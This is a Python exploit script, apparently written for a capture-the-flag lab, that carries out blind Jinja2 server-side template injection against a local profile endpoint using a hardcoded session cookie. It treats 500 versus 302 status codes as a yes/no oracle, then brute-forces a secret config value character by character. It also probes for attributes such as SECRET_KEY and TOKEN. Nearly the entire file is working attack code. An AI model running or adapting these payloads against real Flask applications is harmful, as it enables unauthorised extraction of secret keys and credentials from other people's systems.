import requests
import string
import sys

TARGET = "http://127.0.0.1:32789/profile"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
BASE_DATA = {
    "lastname": "Doe",
    "email": "john@example.com",
    "loan_amount": "10000.0",
    "loan_term_months": "60",
    "monthly_payment": "212.47"
}

TRUE_TRIGGER = "{{''.__class__.__mro__[1].__subclasses__()}}"

def check(payload):
    data = BASE_DATA.copy()
    data["name"] = payload
    try:
        r = requests.post(TARGET, data=data, cookies=COOKIE, allow_redirects=False, timeout=10)
        return r.status_code == 500
    except Exception as e:
        print(f"[!] Error: {e}")
        return False

# Baseline checks
print("[*] Baseline: true trigger alone -> expect 500")
if not check("{% if 1==1 %}" + TRUE_TRIGGER + "{% endif %}"):
    print("[-] TRUE TRIGGER BROKEN"); sys.exit(1)
print("[+] OK")

print("[*] Baseline: false branch -> expect 302")
if check("{% if 1==2 %}" + TRUE_TRIGGER + "{% endif %}"):
    print("[-] FALSE BRANCH BROKEN"); sys.exit(1)
print("[+] OK")

# Diagnostic 1: config.FLAG type
print("\n[*] Diag1: config.FLAG.__class__.__name__")
for t in ["str", "int", "bool", "list", "dict", "NoneType"]:
    p = "{% if config.FLAG.__class__.__name__ == '" + t + "' %}" + TRUE_TRIGGER + "{% endif %}"
    if check(p):
        print(f"  [+] config.FLAG type = {t}")
        break
else:
    print("  [-] unknown type")

# Diagnostic 2: config.FLAG length with > comparison
print("\n[*] Diag2: config.FLAG|length comparisons")
for n in [0, 1, 2, 5, 10, 20, 50]:
    p = "{% if config.FLAG|length > " + str(n) + " %}" + TRUE_TRIGGER + "{% endif %}"
    res = check(p)
    print(f"  length > {n}: {'TRUE(500)' if res else 'FALSE(302)'}")

# Diagnostic 3: request.application.config.FLAG
print("\n[*] Diag3: request.application.config.FLAG existence")
p = "{% if request.application.config.FLAG %}" + TRUE_TRIGGER + "{% endif %}"
if check(p):
    print("  [+] request.application.config.FLAG EXISTS and truthy")
    # Get length
    for n in range(1, 300):
        p2 = "{% if request.application.config.FLAG|length == " + str(n) + " %}" + TRUE_TRIGGER + "{% endif %}"
        if check(p2):
            print(f"  [+] Length = {n}")
            flag_len = n
            break
    else:
        print("  [-] Could not determine length")
        flag_len = 0
    
    if flag_len > 0:
        print(f"\n[*] Extracting request.application.config.FLAG ({flag_len} chars)...")
        extracted = ""
        charset = string.printable.strip().replace("'", "").replace("\\", "")
        for pos in range(flag_len):
            found = False
            for c in charset:
                p3 = "{% if request.application.config.FLAG[" + str(pos) + "] == '" + c + "' %}" + TRUE_TRIGGER + "{% endif %}"
                if check(p3):
                    extracted += c
                    print(f"  [{pos}] = '{c}' -> {extracted}")
                    found = True
                    break
            if not found:
                print(f"  [{pos}] No match, stopping")
                break
        print(f"\n[+] EXTRACTED: {extracted}")
else:
    print("  [-] request.application.config.FLAG does not exist or falsy")

# Diagnostic 4: Try other common flag attribute names on request.application.config
print("\n[*] Diag4: Other config attributes...")
for attr in ["SECRET_KEY", "FLAG", "flag", "SECRET", "KEY", "TOKEN", "DATA", "CONTENT", "VALUE", "SSTI_FLAG", "APP_FLAG", "THE_FLAG", "CTF_FLAG"]:
    p = "{% if request.application.config." + attr + " %}" + TRUE_TRIGGER + "{% endif %}"
    if check(p):
        print(f"  [+] request.application.config.{attr} EXISTS")

# Diagnostic 5: Check if config itself has items we can iterate
print("\n[*] Diag5: config.keys() test")
p = "{% if config.keys %}" + TRUE_TRIGGER + "{% endif %}"
if check(p):
    print("  [+] config.keys exists (callable)")
else:
    print("  [-] config.keys not accessible")

print("\n[*] Done")
